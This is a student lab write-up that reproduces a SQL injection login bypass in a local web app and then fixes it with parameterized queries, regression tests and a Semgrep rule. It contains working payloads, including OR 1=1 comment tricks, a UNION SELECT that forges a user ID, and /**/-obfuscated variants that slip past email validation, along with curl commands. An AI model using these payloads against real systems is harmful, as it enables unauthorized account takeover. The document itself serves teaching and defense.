# Lab 6: SQL injection

# Reproduce

## Normal request
### Request
```text
method: POST
url: http://localhost:8000/api/register
body:
type: json
data: |-
    {
    "email": "alice@x.com",
    "password": "secret123"
    }
auth: inherit
```
### Response
```text
{
  "email": "alice@x.com"
}
```

### Log
```text
INFO:     grouppay:attempt to register alice@x.com password secret123
INFO:     127.0.0.1:36032 - "POST /api/register HTTP/1.1" 200 OK
```

A wrong password fails, as it should: see E-1 and E-4.

## Why it works

Login built its SQL from the email with f-strings:

```python
f"SELECT id, password_hash FROM users WHERE email = '{email}' "
f"AND password_hash = '{hash_password(password)}'"
```

A `'` in the email ends the string, and `--` turns the rest of the line, including the
password check, into a comment. The password itself cannot carry the payload, because it
is hashed before it reaches the SQL.

## Starter (commit `4d3d126`)

The starter takes query parameters. Spaces are sent as `%20`. Alice is registered (uid 1).

| # | Request (`POST`) | Status | Response |
|---|---|---|---|
| E-1 | `/api/login?email=alice@x.com&password=wrongpass1` | 401 | `{"detail":"bad password"}` |
| E-2 | `/api/login?email='%20OR%201=1%20--%20&password=wrongpass1` | **200** | token with `{"uid": 1}`: logged in as Alice |
| E-3 | `/api/login?email=nobody@x.com'%20UNION%20SELECT%204242,'x'%20--%20&password=wrongpass1` | **200** | token with `{"uid": 4242}` |

```bash
curl -X POST "localhost:8000/api/login?email=nobody@x.com'%20UNION%20SELECT%204242,'x'%20--%20&password=wrongpass1"
```

**UNION bypass, not a table dump.** Without the payload, `nobody@x.com` gets 404. In E-3 the
response contains only a token, no database rows. No user 4242 exists, so that ID can only
come from the row the UNION added. The server signed a token for an identity we made up.

## After input validation (Task 5, commit `c63fa48`)

Login now takes a JSON body and the email must be a valid address. All requests use the
password `wrongpass1`.

| # | `email` | Status | Response |
|---|---|---|---|
| E-4 | `alice@x.com` | 401 | `{"detail":"bad password"}` |
| E-4 | `' OR 1=1 -- ` | 422 | not a valid email address |
| E-5 | `'or/**/1=1--@x.com` | **200** | token with `{"uid": 1}`: logged in as Alice |
| E-6 | `'union/**/select/**/*/**/from/**/groups--@x.com` | **200** | token with `{"uid": 1}`, taken from the `groups` table |

```bash
curl -X POST localhost:8000/api/login -H "Content-Type: application/json" \
  -d "{\"email\":\"'or/**/1=1--@x.com\",\"password\":\"wrongpass1\"}"
```

Validation blocked the lecture payloads but not the vulnerability: `'`, `/`, `*`, `=` and `-`
are all legal in an email address, and `/**/` replaces the spaces. E-6 needs at least one
group to exist. It uses `groups` because that table has exactly two columns, like the
original query.

# Fix

Every query now has constant SQL, and the values are bound separately:

```python
query(
    "SELECT id FROM users WHERE email = ? AND password_hash = ?",
    (email, hash_password(password)),
)
```

The database receives the payload as data and looks for a user with that literal email.
The same requests against the fixed app:

| Replayed | Status | Response |
|---|---|---|
| Correct password | 200 | token |
| E-4 wrong password | 401 | `{"detail":"invalid email or password"}` |
| E-5 | 401 | `{"detail":"invalid email or password"}` |
| E-6 | 401 | `{"detail":"invalid email or password"}` |

## Evidence and regression tests

All in `tests/test_sqli.py`. They failed before the fix and pass now.

| Evidence | Test |
|---|---|
| E-2, E-3 | `test_login_bypass_rejected_without_input_validation` (calls the login handler directly, so validation cannot hide a vulnerable query) |
| E-5, E-6 | `test_login_bypass_over_http_rejected` |

# Semgrep

The rule is in `.semgrep/sql.yml` and runs as its own CI job:

```bash
semgrep scan --config .semgrep --error --metrics=off app
```

| Scanned code | Findings | Exit code |
|---|---|---|
| Task 5 (`c63fa48`) | 10 | 1 |
| Fixed | 0 | 0 |

The example rule from the assignment found only 8 of the 10. It missed the login password
check and the expense `INSERT`, whose SQL is joined from several string pieces.

**Known limits:** the rule does not detect SQL built with `+`, `%` or `.format()`, or an
f-string that is stored in a variable first.

CI runs: _links to the failing demo branch and the passing fix follow after the push_
